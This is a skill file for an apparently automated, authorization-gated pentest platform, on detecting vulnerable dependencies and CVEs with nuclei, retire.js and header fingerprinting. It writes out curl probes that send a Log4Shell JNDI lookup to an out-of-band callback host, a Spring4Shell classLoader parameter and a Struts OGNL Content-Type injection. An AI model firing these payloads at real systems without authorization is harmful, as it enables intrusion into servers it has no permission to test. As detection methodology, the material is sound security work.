---
skill_id: skill.family.vulnerable_dependency
name: Vulnerable Dependency (CVE)
version: 1.1.0
category: vulnerability_testing
family_id: vulnerable_dependency
phase_ids:
- P08
- P09
- P22
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: medium
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-cves
optional_tools:
- trivy
- retire-js
- wpscan
- nuclei
fallback_tools:
- trivy
- retire-js
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.vulnerable_components
- skill.vuln.component_memory_corruption
aliases:
- vulnerable dependency
- supply chain
- outdated library
- retire.js
- cve in package
- vulnerable component
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica vulnerable_dependency (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

Vulnerable Dependency (CVE) — Versão detectada casa com CVE conhecido (faixa afetada), com EPSS/explorabilidade.

Família canônica `vulnerable_dependency` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.vulnerable_components`, `skill.vuln.component_memory_corruption`.

# When To Use

- Fase(s) primária(s): P09
- Fases relacionadas: P08, P09, P22
- Gatilhos/aliases: vulnerable dependency, supply chain, outdated library, retire.js, cve in package, vulnerable component

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-cves`

# Execution Strategy

1. correlacionar versão do banner com faixa afetada do CVE (não só 'CVE existe')
2. retire-js para bibliotecas JS vulneráveis no cliente

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-cves | templates por CVE | stage 1 |

# Payload Candidates

- Ver técnicas manuais acima; probes ativos usam payloads do pack operacional.

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: versão confirmada dentro da faixa afetada
- weak: CVE casado por produto sem versão

Política de evidência: cve: sem versão confirmada = candidate com nota de incerteza

# Validation Logic

- **Sinal de confirmação**: Versão detectada casa com CVE conhecido (faixa afetada), com EPSS/explorabilidade.
- **Método seguro**: Confirmar versão via banner/template do CVE específico; priorizar por EPSS.
- **Ferramentas de confirmação**: `nuclei-cves`, `trivy`, `retire-js`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.vulnerable_dependency": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "vulnerable_dependency"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.vulnerable_components, skill.vuln.component_memory_corruption) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.vulnerable_components — Vulnerable and Outdated Component Detection

> Fonte: `skills/vulnerability_testing/vulnerable_components.md` (superseded_by skill.family.vulnerable_dependency)

### Objective

Identify client-side JavaScript libraries the target loads that have known, publicly documented vulnerabilities (OWASP "Vulnerable and Outdated Components"). This is a discovery/evidence skill, not an exploitation one: it proves *which* vulnerable version is loaded so a specific chain (e.g. a known prototype-pollution or XSS gadget in that exact library version) can be pursued as a follow-up hypothesis.

This is deliberately generic — it never hardcodes a target's library list. It reads whatever `<script src>` tags (or already-discovered JS URLs from P03/P08 crawling) the target actually serves, and matches them against retire.js's public, continuously updated vulnerability database. It works identically against any application that ships client-side JS dependencies.

### When To Use

Use whenever a target serves any client-side JavaScript at all — this applies to nearly every modern web application, not a specific stack. Particularly worth prioritizing when:
- P07 technology detection (whatweb) identifies a JS framework/library by name.
- P08 JS endpoint analysis already downloaded/enumerated script bundle URLs.
- The target is a single-page application (heavy client-side dependency surface).

### Preconditions

- At least one reachable page or `.js` URL to scan (P03/P05 endpoint discovery has usually already found the target's root page).
- No authentication required — this reads publicly served static assets.

### Offensive Reasoning

- O que essa descoberta pode permitir? A confirmed vulnerable library version tells you exactly which public CVE/advisory (and often a public PoC) applies — turning "maybe there's a known issue" into "here is the exact issue and its identifier."
- Isso pode gerar pivo? Yes — many client-side library CVEs are DOM XSS, prototype pollution, or ReDoS gadgets that chain into a stored/reflected XSS finding once a real injection point using that library is found (e.g. jQuery `<3.5.0` prototype pollution, Lodash `<4.17.21` prototype pollution).
- Isso pode expor credenciais? Indirectly — a prototype-pollution or XSS gadget in a vulnerable library can be the delivery mechanism for a credential-theft payload.
- Isso pode aumentar superficie? Yes — confirms the technology stack's real dependency versions, informing which other version-specific skills (SSTI engine detection, framework-specific auth bypasses) are worth trying next.
- Isso pode virar attack path? Yes — outdated component -> known CVE -> public exploit -> client_side_rce or account takeover, depending on the specific CVE.

### Execution Strategy

**HOW to run the generic scan:**

The `retire-js` tool (kali-runner profile `retire_js_scan`, script `retire_scan.py`) does the full pipeline in one call:
1. Fetches the target URL's HTML (or treats the target itself as a `.js` file if it already is one).
2. Extracts every same-origin and cross-origin `<script src>` reference.
3. Downloads each one.
4. Runs `retire.js` (Kali binary `retire`, public `jsdelivr`-backed vulnerability database, `--includeOsv` for OSV advisories too) against the downloaded set.
5. Returns structured JSON: `{js_files_downloaded, js_urls, vulnerable_components: [{component, version, severity, identifiers, info}], vulnerable_count}`.

No manual payload construction is needed — the "payload" here is simply which real script tags the page serves, which the tool discovers itself.

**HOW to widen coverage beyond one page:**

If P03/P08 already discovered additional `.js` URLs (via katana, linkfinder, gau) that a single page load wouldn't reveal (e.g. lazy-loaded route chunks), pass them as a comma-separated second argument so they get checked too, rather than re-crawling.

### Tool Mapping

- retire-js: the primary and only required tool — does discovery + vulnerability matching in one pass.
- whatweb: corroborating evidence — confirms the framework/library name+version retire.js reports actually matches what the server advertises (Server/X-Powered-By, generator meta tags).
- nuclei-exposure: checks for exposed `package.json`/`package-lock.json`/`yarn.lock` which, if reachable, gives a more complete and authoritative dependency list than script-tag scraping alone.

### Payload Candidates

Not applicable — this skill has no payloads. Its only "input" is the target URL; its output is a factual library+version+identifier match against a public database.

### MCP Execution Requirements

Compile a Tool Plan for `retire-js` via MCP with `target=<page URL>`. Evidence must include: the exact JS URLs downloaded (`js_urls`), and for each hit, `component`, `version`, and `identifiers` (CVE/GHSA/OSV ids) exactly as retire.js reported them — never paraphrased or summarized away.

### Expected Evidence

- `component_name`: the library name retire.js identified (e.g. `jquery`, `lodash`, `angular`).
- `component_version`: the exact version string extracted from the file.
- `vulnerability_identifiers`: CVE/GHSA/OSV/retire-internal ids from `identifiers`.
- `severity`: retire.js's own severity classification (low/medium/high/critical) — never invent a different one.
- `js_files_downloaded`: proves the scan actually had real files to check (zero downloads = inconclusive, not "no vulnerabilities").

**HOW to confirm a finding:**
- `vulnerable_count > 0` with at least one entry carrying a real identifier (CVE/GHSA/OSV, not an empty `identifiers` object) = confirmed candidate.
- `js_files_downloaded == 0` = inconclusive (nothing to check, not a clean bill of health) — do not report "no vulnerable components" in this case, report "component scan could not run" instead.

### Validation Logic

**HOW to validate — step by step:**

1. Confirm `js_files_downloaded > 0` — a zero-download result is a scan failure, not a negative finding.
2. For each entry in `vulnerable_components`, confirm `identifiers` is non-empty (a real CVE/GHSA/OSV reference exists) — an entry with no identifiers is retire.js noting an old version with no *known* CVE and should not be reported as a vulnerability.
3. Cross-check `component`+`version` against what P07 (whatweb) or the page's own generator/meta tags report, when available, as a sanity check that the extracted version is plausible.

Status decisions:
- `candidate`: `vulnerable_count > 0` with identifiers present — needs no further active exploitation to be a legitimate finding (the vulnerable version itself is the proof), but downstream chaining (actually exploiting the specific CVE) remains a separate hypothesis.
- `inconclusive`: `js_files_downloaded == 0`, or all matched libraries have no CVE-bearing entries.
- `not_applicable`: target serves no client-side JavaScript at all.

### Retry Strategy

If the initial page load yields zero JS URLs (e.g. JS is loaded via a bundler with dynamically-generated `<script>` tags not present in the raw HTML), retry once passing any JS URLs already captured by P08's `chromium-capture` (real browser-rendered DOM sees dynamically inserted scripts that a raw HTML fetch cannot).

### Chaining Opportunities

- Vulnerable jQuery/Lodash/AngularJS version -> prototype pollution -> stored/DOM XSS finding once a real sink is found.
- Vulnerable library with a public RCE PoC -> `client_side_rce` hypothesis, escalated for human review per standard exploitation-boundary rules.
- Confirmed outdated framework version -> informs which version-specific auth-bypass or SSTI skill variant to prioritize next.

### False Positive Controls

- Never report a component as vulnerable without at least one real identifier from retire.js's own output — do not infer vulnerability from version age alone.
- A `js_files_downloaded == 0` result must never be reported as "target has no vulnerable components" — it means the scan didn't run, not that it passed.

### Post-Execution Updates

Update the technology-stack hypothesis with the confirmed library+version list; feed any `client_side_rce`/`prototype_pollution` chaining opportunities into the hypothesis queue for P10/P12 follow-up.

#### Changelog

##### 1.0.0
- Source: platform gap analysis — no existing skill covered OWASP "Vulnerable and Outdated Components" at all.
- Change type: initial_skill
- Added: generic retire.js-backed client-side dependency vulnerability scanning, applicable to any target serving JavaScript.
- Approved by: human_review
- Approved at: 2026-09-23T00:00:00Z

### skill.vuln.component_memory_corruption — Component Memory Corruption Risk Analysis

> Fonte: `skills/vulnerability_testing/component_memory_corruption.md` (superseded_by skill.family.vulnerable_dependency)

### Objective

Assess memory-corruption, parser-crash and native component vulnerability risk by correlating exposed component versions with known CVE advisories and nuclei templates — without crash payloads, exploit reproduction or weaponized PoCs. The goal is to fingerprint what version is running and map it to known-vulnerable ranges; exploitation is a human-reviewed step.

### When To Use

Use when reports or memory mention:
- Heap overflow, buffer over-read, out-of-bounds read/write, use-after-free
- Parser crash on malformed media/file input (image, PDF, audio, video, SVG)
- CVE-like native component issues (ImageMagick, Ghostscript, libpng, libxml2, OpenSSL, curl/libcurl)
- Server processing user-uploaded media files (ImageMagick, GraphicsMagick, ffmpeg, Ghostscript)
- Outdated software versions in HTTP response headers
- Known CVE patterns from HackerOne reports with public PoC or Metasploit module

### Preconditions

- Affected component, package, service or client version is known or fingerprintable.
- Scope allows component risk analysis.
- Crash payloads, exploit PoCs and weaponized reproducers are not executed without human review.

### Offensive Reasoning

- O que essa descoberta pode permitir? Crash, denial of service or code execution in vulnerable components.
- Isso pode gerar pivo? Potentially, but this platform treats it as risk correlation until approved testing exists.
- Isso pode expor credenciais? Not directly; exploitability may later affect confidentiality.
- Isso pode aumentar superficie? Yes, it identifies risky parsers and outdated components.
- Isso pode virar attack path? Yes, if affected versions are confirmed and exploitability is relevant to exposed workflows.

Common HackerOne component patterns:
- **ImageMagick (CVE-2016-3714 "ImageTragick")**: Arbitrary command execution via malicious image file → check version before `/usr/local/bin/convert`.
- **Ghostscript RCE**: Multiple CVEs allow RCE when processing PostScript/PDF — check server-side PDF rendering.
- **libcurl**: Various versions vulnerable to SSRF, heap overflow — check Server and X-Powered-By headers.
- **OpenSSL (Heartbleed, etc.)**: Check TLS handshake version — old OpenSSL versions in SSL record.
- **Apache Struts (CVE-2017-5638)**: Content-Type header injection → RCE via OGNL expression.
- **Log4Shell (CVE-2021-44228)**: JNDI injection via log4j — affects Java apps, check for `${jndi:` processing.
- **Spring4Shell (CVE-2022-22965)**: ClassLoader property binding → RCE in Spring MVC.
- **Prototype Pollution in Node.js**: `__proto__` or `constructor.prototype` in JSON payloads.

### Execution Strategy

**HOW to fingerprint component versions from HTTP headers:**
```bash
### Step 1: Capture all version-revealing headers
curl -sI "https://target.com/" | grep -iE "server:|x-powered-by:|x-aspnet-version:|x-runtime:|via:"

### Expected reveals:
### Server: Apache/2.4.41 (Ubuntu)  → check for Apache CVEs against 2.4.41
### X-Powered-By: PHP/7.2.24       → PHP 7.2 is EOL (end-of-life) — many CVEs
### X-Powered-By: Express           → Node.js (check npm package CVEs)
### X-AspNet-Version: 4.0.30319     → .NET Framework version
### X-Runtime: Ruby/2.7.0           → Ruby runtime version

### Step 2: Capture more from error pages
curl -s "https://target.com/NONEXISTENT_PAGE_1337" | grep -iE "apache|nginx|iis|php|ruby|express|version"
### Error pages often leak more version info than normal responses
```

**HOW to run nuclei for component vulnerability detection:**
```bash
### Nuclei CVE templates — safe, passive detection (no exploit execution)
### Focus on: cves, misconfiguration, exposed-panels, technologies
nuclei -u "https://target.com" \
  -tags cve \
  -severity critical,high,medium \
  -o /tmp/nuclei_cve_results.txt

### Technology fingerprinting only
nuclei -u "https://target.com" \
  -tags tech \
  -o /tmp/nuclei_tech_results.txt

### Specific component checks
nuclei -u "https://target.com" \
  -tags "imagemagick,ghostscript,log4j,struts,spring" \
  -o /tmp/nuclei_component_results.txt
```

**HOW to check for Log4Shell (CVE-2021-44228):**
```bash
### Log4Shell: inject JNDI lookup in headers commonly logged
OOB_HOST="YOUR_HOST.oast.me"  # Requires OOB authorization

### Test JNDI in User-Agent (most commonly logged header)
curl -s "https://target.com/" \
  -H "User-Agent: \${jndi:ldap://${OOB_HOST}/log4j}" \
  -o /dev/null

### Test in X-Forwarded-For and other logged headers  
curl -s "https://target.com/" \
  -H "X-Forwarded-For: \${jndi:dns://${OOB_HOST}/a}" \
  -H "X-Api-Version: \${jndi:dns://${OOB_HOST}/b}" \
  -o /dev/null

### Monitor OOB: DNS lookup from target = Log4Shell confirmed
### IMPORTANT: Only send JNDI payload when OOB callback is explicitly authorized
```

**HOW to check for Spring4Shell (CVE-2022-22965):**
```bash
### Spring4Shell: class.module.classLoader pollution via POST parameters
### Detection: specific 400 error pattern when ClassLoader binding is attempted
curl -s -X POST "https://target.com/login" \
  -d "class.module.classLoader.URLs%5B0%5D=0" \
  -w "\nSTATUS: %{http_code}\n" | head -20
### Status 400 with specific Spring error: vulnerable Spring version
### Status 200 or different error: not vulnerable or patched
```

**HOW to check for Apache Struts OGNL injection:**
```bash
### CVE-2017-5638: OGNL expression in Content-Type
curl -s -X POST "https://target.com/index.action" \
  -H "Content-Type: %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}" \
  -w "\nSTATUS: %{http_code}\n" | head -10
### Unusual 500 error with OGNL stack trace: potentially vulnerable
### Note: This is a safe probe — no command execution payload
```

**HOW to correlate version with CVE database:**
```bash
### After fingerprinting: check NVD/CVE for the identified version
### Example: Apache/2.4.41
### Search: https://nvd.nist.gov/vuln/search/results?query=apache+httpd+2.4.41

### Or via command line:
VERSION="Apache/2.4.41"
echo "Search NVD: https://nvd.nist.gov/vuln/search/results?query=${VERSION// /+}"

### Check if nuclei has templates for this version
nuclei -u "https://target.com" -tags apache -list-templates 2>/dev/null | head -20
```

### Tool Mapping

- nuclei: non-destructive CVE/template correlation and technology fingerprinting.
- curl-headers: version and service header capture.
- manual_review: confirm component/version ambiguity.
- manual_http_probe: fallback for controlled metadata collection.

### Payload Candidates

- No weaponized payload by default.
- Advisory identifier (CVE number).
- Component version fingerprint from HTTP headers.
- Safe detection probes (Log4Shell JNDI — OOB authorized only; Spring4Shell class.module probe).

### MCP Execution Requirements

Compile a Tool Plan for `nuclei` through MCP with safe templates only. Expected evidence must include target version, advisory reference and explicit non-exploitation assessment.

### Expected Evidence

For each component analysis:

- `component_identified`: name and version (`Apache/2.4.41`, `PHP/7.2.24`, `OpenSSL/1.0.1`).
- `detection_method`: HTTP header / error page / nuclei template / safe probe.
- `cve_references`: relevant CVEs for the identified version and their severity.
- `exposure_context`: is the vulnerable component reachable without auth? Is it exposed to the internet?
- `nuclei_findings`: nuclei output for any matched CVE templates (redacted if needed).
- `exploitation_blocked`: explicit statement that no crash payload, exploit PoC, or weaponized reproducer was executed.
- `patch_recommendation`: upgrade path or compensating control suggestion.

**HOW to determine severity:**
- **Critical**: Unauthenticated RCE via known CVE (Log4Shell, Spring4Shell, Struts) on internet-exposed component
- **High**: Authenticated RCE; unauthenticated RCE on internal component; known chain via file upload (ImageMagick on user uploads)
- **Medium**: Component EOL with theoretical CVE exposure; crash risk on file processing endpoints
- **Low**: Version information disclosure allowing CVE research; EOL component with no known critical CVE

### Validation Logic

**HOW to validate — step by step:**

1. **Fingerprint**: capture HTTP headers with version information (`curl -sI`).
2. **Nuclei scan**: run nuclei CVE templates for passive detection.
3. **CVE match**: look up the identified version against NVD/CVE for known vulnerabilities.
4. **Exposure assessment**: is the vulnerable endpoint internet-accessible without auth?
5. **Safe probe** (if applicable): Log4Shell JNDI probe (authorized OOB), Spring4Shell class loader probe.
6. **Document** — do NOT execute crash payloads, PoC exploits, or weaponized reproducers.

Status decisions:
- `validated`: Component/version match plus nuclei template hit or safe OOB probe confirmed. Exploitable CVE for the exact version range confirmed.
- `partial`: Version identified in header but CVE mapping is uncertain (version range overlap), OR nuclei found suspicious template match needing manual review.
- `inconclusive`: Version not fingerprintable; headers hidden; nuclei found nothing for the technology.
- `blocked`: Exploit/crash reproduction requires human review. Version-based risk only documented.

### Retry Strategy

No automatic retry with crash payloads. If version is unknown, collect passive fingerprints from:
- Error pages (`/NONEXISTENT_1337`)
- JavaScript source files (version numbers in comments/filenames)
- Cookie names (JSESSIONID → Java; PHPSESSID → PHP; ASP.NET_SessionId → .NET)
- `robots.txt`, `sitemap.xml` path patterns

### Chaining Opportunities

- Vulnerable component + internet-exposed upload endpoint → RCE chain (human review).
- EOL component + new critical CVE publication → immediate patch priority.
- Version disclosure + known gadget chain → deserialization chain (see deserialization.md).
- Old OpenSSL → TLS attack surface (see crypto_storage.md).

### False Positive Controls

- Distinguish report fact from current-target evidence — CVE published ≠ this target is running that version.
- Confirm version applicability — patch may be backported (common in Debian/RHEL packages).
- Do not infer exploitability from product name alone.
- For nuclei: verify the template actually matched a response indicator, not just a URL pattern.

### Post-Execution Updates

Update offensive_state technologies, evidence strength, human review queue and report risk narrative.

#### Changelog

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Specific header fingerprinting commands, nuclei CVE scan commands, Log4Shell/Spring4Shell/Struts safe probe patterns, CVE correlation methodology, component-to-CVE mapping guidance, severity classification with exposure context.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: gist-risk-coverage-2026-05-20
- Change type: initial_skill
- Added learning: HackerOne manifest includes heap overflow and buffer over-read reports that require component risk analysis, not exploit automation.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
